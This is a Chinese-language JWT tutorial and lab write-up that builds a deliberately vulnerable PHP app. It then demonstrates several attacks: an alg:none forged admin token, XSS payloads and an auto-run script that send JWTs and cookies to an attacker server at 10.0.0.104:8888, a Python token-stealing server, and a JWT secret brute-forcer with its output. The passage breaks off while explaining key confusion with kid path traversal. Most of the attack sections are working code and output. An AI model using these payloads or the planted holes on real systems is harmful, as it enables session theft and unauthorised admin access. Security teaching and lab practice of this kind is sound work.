# **· 什么是JWT**

> **JWT（JSON Web Token）** 是一个开放标准（RFC 7519），它定义了一种紧凑且自包含的方式，用于在各方之间安全地传输信息作为 JSON 对象。

## 1. 特点

**紧凑**：体积小，可通过 URL、POST 参数或 HTTP 头部发送

**自包含**：令牌本身包含了所有必要的用户信息，避免了多次查询数据库

**可验证**：使用数字签名保证信息的`完整性`和`可用性`

## 2. 使用场景

`身份认证`

用户登录后，服务器生成 JWT 返回给客户端。客户端在后续请求中携带 JWT，服务器验证令牌有效性。

`信息交换`

安全地在不同系统间传递信息，由于有签名，可以确保信息未被篡改。

## 3. JWT 的结构`*`

> JWT 由`三部分`组成，用点号 `.` 分隔：

```json
Header.Payload.Signature
```

> 示例：

```json
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

### (1) Header(头部)

> 包含`令牌类型`和`签名算法`

```json
{
  "alg": "HS256",  // 签名算法：HMAC-SHA256
  "typ": "JWT"     // 令牌类型
}
→ 经过 Base64Url 编码后形成第一部分
```

### (2) Payload(载荷)

> 包含`声明（Claims）`，即要`传递的信息`

**声明类型：**

#### 注册声明

`标准字段，非强制但推荐`

```json
{
  "iss": "issuer",        // 签发者
  "exp": 1672531200,      // 过期时间
  "sub": "subject",       // 主题
  "aud": "audience",      // 接收方
  "nbf": 1672527600,      // 生效时间
  "iat": 1672527600,      // 签发时间
  "jti": "unique-id"      // 令牌ID
}
```

#### 公共声明

`可自定义，但应避免冲突`

#### 私有声明

`各方共同约定的自定义信息`

```json
{
  "user_id": 12345,
  "username": "john_doe",
  "roles": ["user", "admin"]
}
→ 经过 Base64Url 编码后形成第二部分
```

### (3) Signature(签名)

> 将编码后的 header 和 payload 用指定算法签名，确保`信息完整性`和`验证发送方`

**生成公式：**

```bash
HMACSHA256(
  base64UrlEncode(header) + "." + base64UrlEncode(payload),
  secret-key
)
```

## 4. JWT 的工作流程

![1764249306382](images/1764249306382.png)

**用户登录**：客户端发送用户名密码到认证端点

**服务器验证**：服务器验证凭证，从数据库获取用户信息

**生成JWT**：服务器创建JWT，包含用户信息和过期时间，并用密钥签名

**返回令牌**：服务器将JWT返回给客户端

**客户端存储**：客户端保存JWT（通常在前端存储）

**后续请求**：客户端在HTTP头部携带JWT：`Authorization: Bearer <token>`

**服务器验证**：服务器验证JWT签名和有效期，无需查询会话存储

**返回数据**：验证通过后返回请求的资源

## 5. JWT vs Session Cookies

| 特性       | JWT              | Session Cookies          |
| :--------- | :--------------- | :----------------------- |
| 状态       | 无状态           | 有状态                   |
| 扩展性     | 容易水平扩展     | 需要会话亲和性或共享存储 |
| 性能       | 减少数据库查询   | 每次请求都需要会话查询   |
| 移动端支持 | 好               | 一般                     |
| 跨域       | 容易             | 需要额外配置             |
| 安全性     | 依赖前端存储安全 | 依赖 Cookie 安全特性     |

---

# **· JWT漏洞复现**

> 环境：Ubuntu20.4 + PHP 7.4.3

## 1. 环境搭建

> 安装必要的 PHP 扩展

```bash
sudo apt update
sudo apt install php-json php-mbstring php-openssl
sudo systemctl restart apache2
```

> 配置 config.php

```php
<?php
// config.php
class Config {
    const SECRET_KEY = 'weak_secret_key_123'; // 弱密钥，用于演示
    const SECRET_KEY_STRONG = 'ThisIsAStrongSecretKeyForHS256Algorithm2024!';
    const ALGORITHM = 'HS256';
    // 模拟用户数据库
    public static $users = [
        'admin' => [
            'password' => 'admin123', // 明文密码，仅用于演示
            'role' => 'admin',
            'user_id' => 1
        ],
        'user' => [
            'password' => 'user123',
            'role' => 'user', 
            'user_id' => 2
        ]
    ];
    // 令牌黑名单（模拟）
    public static $blacklist = [];
}
?>
```

> 创建 JWT 工具类

```php
touch jwt_utils.php
```

```php
<?php
// jwt_utils.php
require_once 'config.php';
class JWTUtils {    
    // Base64Url 编码
    private static function base64url_encode($data) {
        return rtrim(strtr(base64_encode($data), '+/', '-_'), '=');
    }    
    // Base64Url 解码  
    private static function base64url_decode($data) {
        return base64_decode(str_pad(strtr($data, '-_', '+/'), strlen($data) % 4, '=', STR_PAD_RIGHT));
    }    
    // 生成 JWT
    public static function generate_jwt($payload, $secret = null, $algorithm = 'HS256') {
        if ($secret === null) {
            $secret = Config::SECRET_KEY;
        }        
        $header = [
            'alg' => $algorithm,
            'typ' => 'JWT'
        ];        
        $encoded_header = self::base64url_encode(json_encode($header));
        $encoded_payload = self::base64url_encode(json_encode($payload));
        
        $signature = self::base64url_encode(
            self::sign("$encoded_header.$encoded_payload", $secret, $algorithm)
        );        
        return "$encoded_header.$encoded_payload.$signature";
    }    
    // 签名
    private static function sign($data, $secret, $algorithm) {
        switch ($algorithm) {
            case 'HS256':
                return hash_hmac('sha256', $data, $secret, true);
            case 'HS512':
                return hash_hmac('sha512', $data, $secret, true);
            case 'none':
                return '';
            default:
                throw new Exception("Algorithm not supported");
        }
    }    
    // 验证 JWT
    public static function verify_jwt($jwt, $secret = null) {
        if ($secret === null) {
            $secret = Config::SECRET_KEY;
        }        
        $parts = explode('.', $jwt);
        if (count($parts) != 3) {
            return false;
        }     
        list($encoded_header, $encoded_payload, $encoded_signature) = $parts;      
        try {
            $header = json_decode(self::base64url_decode($encoded_header), true);
            $payload = json_decode(self::base64url_decode($encoded_payload), true);            
            // 检查算法
            if (isset($header['alg'])) {
                $algorithm = $header['alg'];               
                // 算法为 none 的漏洞
                if ($algorithm === 'none') {
                    // 不验证签名，直接返回payload
                    return $payload;
                }                
                // 验证签名
                $signature = self::base64url_decode($encoded_signature);
                $expected_signature = self::sign("$encoded_header.$encoded_payload", $secret, $algorithm);
                
                if (hash_equals($signature, $expected_signature)) {
                    return $payload;
                }
            }
        } catch (Exception $e) {
            error_log("JWT verification error: " . $e->getMessage());
        }        
        return false;
    }    
    // 检查令牌是否在黑名单中
    public static function is_blacklisted($jwt) {
        return in_array($jwt, Config::$blacklist);
    }
    // 将令牌加入黑名单
    public static function blacklist_token($jwt) {
        Config::$blacklist[] = $jwt;
    }
}
?>
```

> 登录页面 (login.php)

```php
<?php
// protected.php
require_once 'jwt_utils.php';

session_start();

// 从多个位置获取 JWT（模拟不安全实现）
$jwt = $_SESSION['jwt'] ?? $_COOKIE['auth_token'] ?? $_GET['token'] ?? '';

if (!$jwt) {
    header('Location: login.php');
    exit;
}

// 验证 JWT
$payload = JWTUtils::verify_jwt($jwt);

if (!$payload) {
    die("无效的 JWT 令牌！");
}

// 检查是否在黑名单中
if (JWTUtils::is_blacklisted($jwt)) {
    die("令牌已被撤销！");
}

$username = $payload['username'] ?? '未知用户';
$role = $payload['role'] ?? 'user';
?>

<!DOCTYPE html>
<html>
<head>
    <title>受保护页面</title>
    <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 0 auto; padding: 20px; }
        .info { background: #e7f3ff; padding: 15px; border-radius: 5px; margin: 20px 0; }
        .admin-only { background: #fff3cd; padding: 15px; border-radius: 5px; margin: 20px 0; }
        pre { background: #f8f9fa; padding: 10px; border: 1px solid #ddd; }
    </style>
</head>
<body>
    <h1>受保护页面</h1>
    
    <div class="info">
        <h3>用户信息：</h3>
        <p><strong>用户名：</strong> <?php echo htmlspecialchars($username); ?></p>
        <p><strong>角色：</strong> <?php echo htmlspecialchars($role); ?></p>
        <p><strong>当前 JWT：</strong> <code style="word-break: break-all;"><?php echo htmlspecialchars($jwt); ?></code></p>
        
        <h4>解码的 Payload：</h4>
        <pre><?php echo json_encode($payload, JSON_PRETTY_PRINT); ?></pre>
    </div>
    
    <?php if ($role === 'admin'): ?>
    <div class="admin-only">
        <h3>🔐 管理员专属内容</h3>
        <p>这是只有管理员才能看到的内容！</p>
        <p>系统敏感信息：数据库密码 = "SuperSecretDB2024!"</p>
    </div>
    <?php endif; ?>
    
    <div style="margin-top: 30px;">
        <h3>漏洞测试：</h3>
        <ul>
            <li><a href="logout.php">退出登录</a></li>
            <li><a href="admin.php">尝试访问管理员页面</a></li>
            <li><a href="#" onclick="alert('当前JWT: ' + document.cookie)">模拟XSS窃取令牌</a></li>
        </ul>
    </div>
</body>
</html>
```

> 受保护页面 (protected.php)

```php
<?php
// protected.php
require_once 'jwt_utils.php';

session_start();

// 从多个位置获取 JWT（模拟不安全实现）
$jwt = $_SESSION['jwt'] ?? $_COOKIE['auth_token'] ?? $_GET['token'] ?? '';

if (!$jwt) {
    header('Location: login.php');
    exit;
}

// 验证 JWT
$payload = JWTUtils::verify_jwt($jwt);

if (!$payload) {
    die("无效的 JWT 令牌！");
}

// 检查是否在黑名单中
if (JWTUtils::is_blacklisted($jwt)) {
    die("令牌已被撤销！");
}

$username = $payload['username'] ?? '未知用户';
$role = $payload['role'] ?? 'user';
?>

<!DOCTYPE html>
<html>
<head>
    <title>受保护页面</title>
    <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 0 auto; padding: 20px; }
        .info { background: #e7f3ff; padding: 15px; border-radius: 5px; margin: 20px 0; }
        .admin-only { background: #fff3cd; padding: 15px; border-radius: 5px; margin: 20px 0; }
        pre { background: #f8f9fa; padding: 10px; border: 1px solid #ddd; }
    </style>
</head>
<body>
    <h1>受保护页面</h1>
    
    <div class="info">
        <h3>用户信息：</h3>
        <p><strong>用户名：</strong> <?php echo htmlspecialchars($username); ?></p>
        <p><strong>角色：</strong> <?php echo htmlspecialchars($role); ?></p>
        <p><strong>当前 JWT：</strong> <code style="word-break: break-all;"><?php echo htmlspecialchars($jwt); ?></code></p>
        
        <h4>解码的 Payload：</h4>
        <pre><?php echo json_encode($payload, JSON_PRETTY_PRINT); ?></pre>
    </div>
    
    <?php if ($role === 'admin'): ?>
    <div class="admin-only">
        <h3>🔐 管理员专属内容</h3>
        <p>这是只有管理员才能看到的内容！</p>
        <p>系统敏感信息：数据库密码 = "SuperSecretDB2024!"</p>
    </div>
    <?php endif; ?>
    
    <div style="margin-top: 30px;">
        <h3>漏洞测试：</h3>
        <ul>
            <li><a href="logout.php">退出登录</a></li>
            <li><a href="admin.php">尝试访问管理员页面</a></li>
            <li><a href="#" onclick="alert('当前JWT: ' + document.cookie)">模拟XSS窃取令牌</a></li>
        </ul>
    </div>
</body>
</html>
```

> 管理员页面 (admin.php)

```php
<?php
// admin.php - 只有管理员可以访问
require_once 'jwt_utils.php';

session_start();

$jwt = $_SESSION['jwt'] ?? $_COOKIE['auth_token'] ?? $_GET['token'] ?? '';

if (!$jwt) {
    header('Location: login.php');
    exit;
}

$payload = JWTUtils::verify_jwt($jwt);

if (!$payload || ($payload['role'] ?? 'user') !== 'admin') {
    http_response_code(403);
    die("❌ 权限不足！需要管理员权限。当前角色: " . ($payload['role'] ?? 'unknown'));
}

echo "<h1>🔑 管理员控制面板</h1>";
echo "<p>欢迎管理员 " . htmlspecialchars($payload['username'] ?? '') . "!</p>";
echo "<div style='background:gold; padding:15px;'>";
echo "<h3>系统管理功能：</h3>";
echo "<ul>";
echo "<li>用户管理</li>";
echo "<li>系统配置</li>";
echo "<li>数据库备份</li>";
echo "<li>日志查看</li>";
echo "</ul>";
echo "</div>";
echo "<p><a href='protected.php'>返回受保护页面</a></p>";
```

>  退出登录 (logout.php)

```php
<?php
// logout.php
require_once 'jwt_utils.php';

session_start();

// 获取当前令牌
$jwt = $_SESSION['jwt'] ?? $_COOKIE['auth_token'] ?? '';

if ($jwt) {
    // 将令牌加入黑名单（演示令牌撤销）
    JWTUtils::blacklist_token($jwt);
}

// 清除 session 和 cookie
session_destroy();
setcookie('auth_token', '', time() - 3600, '/');

echo "<h1>已退出登录</h1>";
echo "<p>令牌已加入黑名单。</p>";
echo "<p><a href='login.php'>重新登录</a></p>";
```

> 完成

![1764251248756](images/1764251248756.png)

## 2.漏洞复现

### (1) 签名验证绕过 + 越权

> 获取管理员JWT令牌

![1764328491855](images/1764328491855.png)

![1764328586934](images/1764328586934.png)

```json
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY0MzI4NTY5LCJleHAiOjE3NjQzMjg4Njl9.NjAhfwo0dfRg90_7l53rE1vy6RFRWdYYwzPTuXbQh4s
```

> 解码令牌
>
> https://www.jwt.io/
>
> burp解码器也可以，这个在线网站更加清晰

![1764328718182](images/1764328718182.png)

> 解码后的头部

```JSON
{
  "alg": "HS256",
  "typ": "JWT"
}
```

> 解码载荷

```JSON
{
  "user_id": 1,
  "username": "admin",
  "role": "admin",
  "iat": 1764328569,
  "exp": 1764328869
}
```

> 登录普通用户

![1764329185882](images/1764329185882.png)

```json
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciIsImlhdCI6MTc2NDMyOTE3MCwiZXhwIjoxNzY0MzI5NDcwfQ.q0AUDUCZ_YDclqpkaQjADdnZQWDqI-ZcJSjeX4t7SyM
```

> 解码，修改

![1764329359098](images/1764329359098.png)

- Header: 改为 `{"alg":"none","typ":"JWT"}`
- Payload: 修改 `"role":"admin"`

![1764329919724](images/1764329919724.png)

```json
{"alg":"none","typ":"JWT"} -> eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
```

![1764329991800](images/1764329991800.png)

```json
{"user_id":1,"username":"admin","role":"admin","iat":1764329170,"exp":1764329470} -> eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY0MzI5MTcwLCJleHAiOjE3NjQzMjk0NzB9
```

> 新的JWT令牌

```json
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY0MzI5MTcwLCJleHAiOjE3NjQzMjk0NzB9.
# 一定要删除签名部分！
```

> 直接访问管理员页面

```http
GET /jwt_test/admin.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY0MzI5MTcwLCJleHAiOjE3NjQzMjk0NzB9.
```

![1764330651622](images/1764330651622.png)

### (2) XSS获取令牌

> KaliLinux上创建攻击者服务器

```python
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse
import datetime
import json

class TokenHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        # 解析查询参数
        parsed_path = urllib.parse.urlparse(self.path)
        query_params = urllib.parse.parse_qs(parsed_path.query)
        
        # 记录被盗的令牌
        if 'token' in query_params:
            token = query_params['token'][0]
            print(f"\n[!] 令牌被盗! 时间: {datetime.datetime.now()}")
            print(f"[!] 来源 IP: {self.client_address[0]}")
            print(f"[!] User-Agent: {self.headers.get('User-Agent', 'Unknown')}")
            print(f"[!] JWT Token: {token}")
            
            # 解码并显示令牌内容
            try:
                parts = token.split('.')
                if len(parts) == 3:
                    import base64
                    import json as json_lib
                    
                    # Base64Url 解码
                    def base64url_decode(data):
                        return base64.urlsafe_b64decode(data + '=' * (4 - len(data) % 4))
                    
                    header = json_lib.loads(base64url_decode(parts[0]))
                    payload = json_lib.loads(base64url_decode(parts[1]))
                    
                    print(f"[!] JWT Header: {json_lib.dumps(header, indent=2)}")
                    print(f"[!] JWT Payload: {json_lib.dumps(payload, indent=2)}")
                    
                    # 保存到文件
                    with open('stolen_tokens.log', 'a') as f:
                        f.write(f"\n=== 令牌被盗 {datetime.datetime.now()} ===\n")
                        f.write(f"来源IP: {self.client_address[0]}\n")
                        f.write(f"User-Agent: {self.headers.get('User-Agent', 'Unknown')}\n")
                        f.write(f"完整令牌: {token}\n")
                        f.write(f"Header: {json_lib.dumps(header)}\n")
                        f.write(f"Payload: {json_lib.dumps(payload)}\n")
                        f.write("="*50 + "\n")
                        
                except Exception as e:
                    print(f"[!] 解码令牌时出错: {e}")
            
            # 返回 1x1 透明 GIF 图片
            self.send_response(200)
            self.send_header('Content-type', 'image/gif')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            
            # 1x1 透明 GIF
            gif_data = base64.b64decode(b'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7')
            self.wfile.write(gif_data)
            return
        
        # 默认响应
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(b'Token Stealer Server Running')
    
    def log_message(self, format, *args):
        # 禁用默认日志输出
        return

if __name__ == '__main__':
    print("[*] 启动令牌窃取服务器...")
    print("[*] 监听地址: http://10.0.0.104:8888")
    print("[*] 等待被盗令牌...")
    
    server = HTTPServer(('0.0.0.0', 8888), TokenHandler)
    server.serve_forever()
EOF
```

> 启动PythonHttp服务器

![1764331649746](images/1764331649746.png)

> xss漏洞页面

```php
<?php
require_once 'jwt_utils.php';
session_start();
$jwt = $_SESSION['jwt'] ?? $_COOKIE['auth_token'] ?? '';
if (!$jwt) {
    header('Location: login.php');
    exit;
}
$payload = JWTUtils::verify_jwt($jwt);
if (!$payload) {
    die("无效的 JWT 令牌！");
}
$search_query = $_GET['q'] ?? '';
$user_message = $_POST['message'] ?? '';
?>
<!DOCTYPE html>
<html>
<head>
    <title>评论系统 - XSS 漏洞演示</title>
    <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 0 auto; padding: 20px; }
        .vulnerable-area { background: #fff3cd; padding: 20px; border: 2px dashed #ffc107; margin: 20px 0; }
        .stolen-info { background: #f8d7da; padding: 15px; margin: 10px 0; }
        pre { background: #f8f9fa; padding: 10px; border: 1px solid #ddd; }
    </style>
</head>
<body>
    <h1>💀 存在 XSS 漏洞的评论系统</h1>
    <div class="info">
        <h3>当前用户: <?php echo htmlspecialchars($payload['username']); ?></h3>
        <p><strong>您的 JWT 令牌:</strong> <code id="currentToken"><?php echo htmlspecialchars($jwt); ?></code></p>
    </div>
    <div class="vulnerable-area">
        <h2>🔍 搜索功能 (反射型 XSS)</h2>
        <form method="GET">
            <input type="text" name="q" placeholder="搜索..." style="width: 300px; padding: 8px;">
            <button type="submit">搜索</button>
        </form>        
        <?php if ($search_query): ?>
            <div style="margin-top: 15px;">
                <h3>搜索结果: </h3>
                <!-- 故意不转义，存在 XSS 漏洞 -->
                <p><?php echo $search_query; ?></p>
            </div>
        <?php endif; ?>
    </div>
    <div class="vulnerable-area">
        <h2>💬 评论系统 (存储型 XSS)</h2>
        <form method="POST">
            <textarea name="message" placeholder="留下您的评论..." style="width: 100%; height: 80px; padding: 8px;"></textarea>
            <button type="submit">提交评论</button>
        </form>        
        <?php
        if ($user_message && !isset($_SESSION['comments'])) {
            $_SESSION['comments'] = [];
        }
        if ($user_message) {
            $_SESSION['comments'][] = [
                'user' => $payload['username'],
                'message' => $user_message,
                'time' => date('Y-m-d H:i:s')
            ];
        }     
        if (isset($_SESSION['comments'])): 
        ?>
            <div style="margin-top: 20px;">
                <h3>用户评论:</h3>
                <?php foreach ($_SESSION['comments'] as $comment): ?>
                    <div style="border: 1px solid #ddd; padding: 10px; margin: 10px 0;">
                        <strong><?php echo $comment['user']; ?></strong> 
                        <small><?php echo $comment['time']; ?></small>
                        <p><?php echo $comment['message']; ?></p>  <!-- XSS 漏洞 -->
                    </div>
                <?php endforeach; ?>
            </div>
        <?php endif; ?>
    </div>
    <div class="vulnerable-area">
        <h2>🎯 XSS 攻击演示</h2>        
        <h3>攻击示例 1: 窃取 JWT 令牌</h3>
        <p>在搜索框中输入以下 payload:</p>
        <pre>&lt;script&gt;
var token = document.getElementById('currentToken').innerText;
var img = new Image();
img.src = 'http://10.0.0.104:8888/steal?token=' + encodeURIComponent(token);
&lt;/script&gt;</pre>
        <h3>攻击示例 2: 窃取 Cookie</h3>
        <pre>&lt;script&gt;
var img = new Image();
img.src = 'http://10.0.0.104:8888/steal?cookie=' + encodeURIComponent(document.cookie);
&lt;/script&gt;</pre>
        <h3>攻击示例 3: 重定向到恶意页面</h3>
        <pre>&lt;script&gt;window.location='http://10.0.0.104:8888/phishing.html';&lt;/script&gt;</pre>
    </div>
    <div style="margin-top: 30px;">
        <h3>🔧 手动测试链接:</h3>
        <?php
        $malicious_url = urlencode("<script>var token=document.getElementById('currentToken').innerText;var img=new Image();img.src='http://10.0.0.104:8888/steal?token='+encodeURIComponent(token);</script>");
        ?>
        <p><a href="xss_vulnerable.php?q=<?php echo $malicious_url; ?>">点击测试 XSS 攻击 (自动窃取令牌)</a></p>        
        <p><a href="protected.php">返回受保护页面</a></p>
    </div>
    <!-- 隐藏的恶意脚本演示 -->
    <script>
        function stealToken() {
            var cookies = document.cookie.split(';');
            var token = '';
            for (var i = 0; i < cookies.length; i++) {
                var cookie = cookies[i].trim();
                if (cookie.startsWith('auth_token=')) {
                    token = cookie.substring('auth_token='.length);
                    break;
                }
            }
            if (!token) {
                var tokenElement = document.getElementById('currentToken');
                if (tokenElement) {
                    token = tokenElement.innerText;
                }
            }       
            if (token) {
                console.log('窃取到令牌:', token);             
                var img = new Image();
                img.src = 'http://10.0.0.104:8888/steal?method=image&token=' + encodeURIComponent(token);                
                fetch('http://10.0.0.104:8888/steal?method=fetch&token=' + encodeURIComponent(token))
                    .catch(err => console.log('Fetch failed:', err));
                

                var xhr = new XMLHttpRequest();
                xhr.open('GET', 'http://10.0.0.104:8888/steal?method=xhr&token=' + encodeURIComponent(token), true);
                xhr.send();
            }
        }
        setTimeout(stealToken, 1000);
    </script>
</body>
</html>
```

![1764331918702](images/1764331918702.png)

> xss Payload

```js
<script>var token=document.cookie.match(/auth_token=([^;]+)/);if(token){var img=new Image();img.src='http://10.0.0.104:8888/steal?token='+token[1];}</script>
```

> 攻击

![1764331982886](images/1764331982886.png)

![1764332243194](images/1764332243194.png)

```bash
┌──(root㉿jarway)-[~]
└─# python server.py 
[*] 启动令牌窃取服务器...
[*] 监听地址: http://0.0.0.0:8888
[*] 等待被盗令牌...
[*] 按 Ctrl+C 停止服务器

[*] 收到请求: /steal?method=fetch&token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY0MzMwNjk5LCJleHAiOjE3NjQzMzA5OTl9.nFKdF7_P06pWVHMr4LODmldiA3C7Pvu3-1pnej7HElg
[*] 来源 IP: 10.0.0.1
[*] User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
[!] 令牌被盗! 时间: 2025-11-28 07:11:36.711813
[!] JWT Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY0MzMwNjk5LCJleHAiOjE3NjQzMzA5OTl9.nFKdF7_P06pWVHMr4LODmldiA3C7Pvu3-1pnej7HElg
[!] JWT Header: {
  "alg": "HS256",
  "typ": "JWT"
}
[!] JWT Payload: {
  "user_id": 1,
  "username": "admin",
  "role": "admin",
  "iat": 1764330699,
  "exp": 1764330999
}
[+] 令牌已保存到 stolen_tokens.log
```

### (3) 弱密钥爆破

```python
#!/usr/bin/env python3
# jwt_secret_brute.py

import jwt
import base64
import json
import sys
import requests
from concurrent.futures import ThreadPoolExecutor

# 常见弱密钥字典
COMMON_SECRETS = [
    "secret", "password", "123456", "admin", "key",
    "token", "jwt", "secretkey", "supersecret", "weak_secret",
    "test", "demo", "default", "weak_secret_key_123",  # 针对演示环境
    "ThisIsAStrongSecretKeyForHS256Algorithm2024!",    # 强密钥尝试
    "secret123", "jwtsecret", "mysecret", "api_secret",
    "1234567890", "qwerty", "password123", "letmein"
]

def load_custom_wordlist(wordlist_file):
    """加载自定义字典文件"""
    try:
        with open(wordlist_file, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] 字典文件 {wordlist_file} 未找到")
        return []

def decode_jwt_without_verification(token):
    """不解码签名，只获取header和payload"""
    try:
        parts = token.split('.')
        if len(parts) != 3:
            return None, None
            
        header = json.loads(base64.b64decode(parts[0] + '=' * (-len(parts[0]) % 4)))
        payload = json.loads(base64.b64decode(parts[1] + '=' * (-len(parts[1]) % 4)))
        
        return header, payload
    except Exception as e:
        print(f"[!] 解码JWT失败: {e}")
        return None, None

def try_secret(token, secret, algorithm='HS256'):
    """尝试使用特定密钥验证JWT"""
    try:
        # 尝试解码验证
        decoded = jwt.decode(token, secret, algorithms=[algorithm])
        return True, secret, decoded
    except jwt.InvalidTokenError:
        return False, secret, None
    except Exception as e:
        return False, secret, None

def online_brute_force(target_url, token, secrets, headers=None):
    """在线爆破 - 通过发送请求测试密钥有效性"""
    successful_secrets = []
    
    for secret in secrets:
        try:
            # 使用密钥重新签名
            header, payload = decode_jwt_without_verification(token)
            if not header or not payload:
                continue
                
            new_token = jwt.encode(payload, secret, algorithm=header.get('alg', 'HS256'))
            
            # 发送测试请求
            test_headers = headers.copy() if headers else {}
            test_headers['Authorization'] = f'Bearer {new_token}'
            
            response = requests.get(target_url, headers=test_headers, timeout=5)
            
            if response.status_code == 200:
                print(f"[+] 在线爆破成功! 密钥: {secret}")
                successful_secrets.append(secret)
                
        except Exception as e:
            continue
    
    return successful_secrets

def brute_force_jwt(token, secrets_list, max_workers=10):
    """离线爆破JWT密钥"""
    print(f"[*] 开始爆破JWT密钥...")
    print(f"[*] 目标令牌: {token[:50]}...")
    print(f"[*] 测试密钥数量: {len(secrets_list)}")
    print(f"[*] 线程数: {max_workers}")
    print("-" * 50)
    
    header, payload = decode_jwt_without_verification(token)
    if header:
        print(f"[*] JWT算法: {header.get('alg', '未知')}")
        print(f"[*] 用户: {payload.get('username', '未知')}")
        print(f"[*] 角色: {payload.get('role', '未知')}")
    print("-" * 50)
    
    found_secrets = []
    
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = {
            executor.submit(try_secret, token, secret, header.get('alg', 'HS256') if header else 'HS256'): 
            secret for secret in secrets_list
        }
        
        for future in futures:
            success, secret, decoded = future.result()
            if success:
                print(f"[+] 爆破成功! 密钥: {secret}")
                found_secrets.append(secret)
    
    if not found_secrets:
        print("[-] 爆破失败：未找到密钥")
    return found_secrets

def main():
    if len(sys.argv) < 2:
        print("用法:")
        print("  python3 jwt_key_crash.py <JWT_TOKEN> [wordlist_file]")
        print("  python3 jwt_key_crash.py --online <URL> <JWT_TOKEN>")
        sys.exit(1)
    
    if sys.argv[1] == "--online":
        # 在线模式
        if len(sys.argv) < 4:
            print("在线模式用法: python3 key_crash.py --online <目标URL> <JWT_TOKEN>")
            sys.exit(1)
        
        target_url = sys.argv[2]
        token = sys.argv[3]
        secrets = COMMON_SECRETS
        
        if len(sys.argv) > 4:
            secrets.extend(load_custom_wordlist(sys.argv[4]))
        
        print(f"[*] 开始在线爆破: {target_url}")
        successful = online_brute_force(target_url, token, secrets)
        
    else:
        # 离线模式
        token = sys.argv[1]
        secrets = COMMON_SECRETS.copy()
        
        if len(sys.argv) > 2:
            custom_secrets = load_custom_wordlist(sys.argv[2])
            secrets.extend(custom_secrets)
            print(f"[*] 加载自定义字典: {len(custom_secrets)} 个密钥")
        
        brute_force_jwt(token, secrets)

if __name__ == "__main__":
    main()
```

> 运行脚本

```bash
python3 jwt_key_crash.py "JWT_TOKEN"
# 使用自定义字典
python3 jwt_key_crash.py "JWT_TOKEN" wordlist.txt
```

![1764333616775](images/1764333616775.png)

```bash
[*] 开始爆破JWT密钥...
[*] 目标令牌: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkI...
[*] 测试密钥数量: 23
[*] 线程数: 10
--------------------------------------------------
[*] JWT算法: HS256
[*] 用户: admin
[*] 角色: admin
--------------------------------------------------
[+] 爆破成功! 密钥: weak_secret_key_123
```

### (4) KID注入(RCE)

`原理`

> **第1步：获取服务器的公钥**

- 攻击者首先需要获取用于验证RS256签名的公钥。这个公钥通常很容易获得，例如通过：
  - `/.well-known/jwks.json` 端点。
  - 应用的源代码或开源仓库。
  - 其他公开API端点。

> **第2步：伪造恶意JWT**

**修改头部**：将一个合法的JWT（原本是RS256）的头部修改。

- 将 `{"alg": "RS256", "typ": "JWT"}` 改为 `{"alg": "HS256", "typ": "JWT"}`。
- 可能还会注入一个 `"kid"`（Key ID）参数，如果服务器使用了密钥库，这就是 **KID** 的由来。攻击者可能将 `kid` 指向一个他可控的密钥文件，或者利用目录遍历（如 `"kid": "../../public/key.pem"`）让服务器使用公钥文件作为HMAC密钥。

**修改载荷**：修改JWT的第二部分，写入攻击者想要的数据，例如将用户名改为 `admin`。

```json
{"user": "admin", "exp": ...}
```

**生成签名**：

- 使用 **服务器的公钥** 作为HMAC算法的**密钥**。
- 对修改后的头部和载荷（经过Base64Url编码并用点号连接）使用 **HS256** 算法进行签名。
- 将签名附加到JWT的第三部分。

最终，攻击者得到了一个伪造的JWT：
`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.SignatureGeneratedWithPublicKey`

> **第3步：发送并利用**

攻击者将这个伪造的JWT在请求中发送给服务器（通常在 `Authorization: Bearer <token>` 头中）。

> **第4步：服务器的验证过程（漏洞触发）**

服务器接收到JWT。

解码头部，发现 `"alg": "HS256"`。

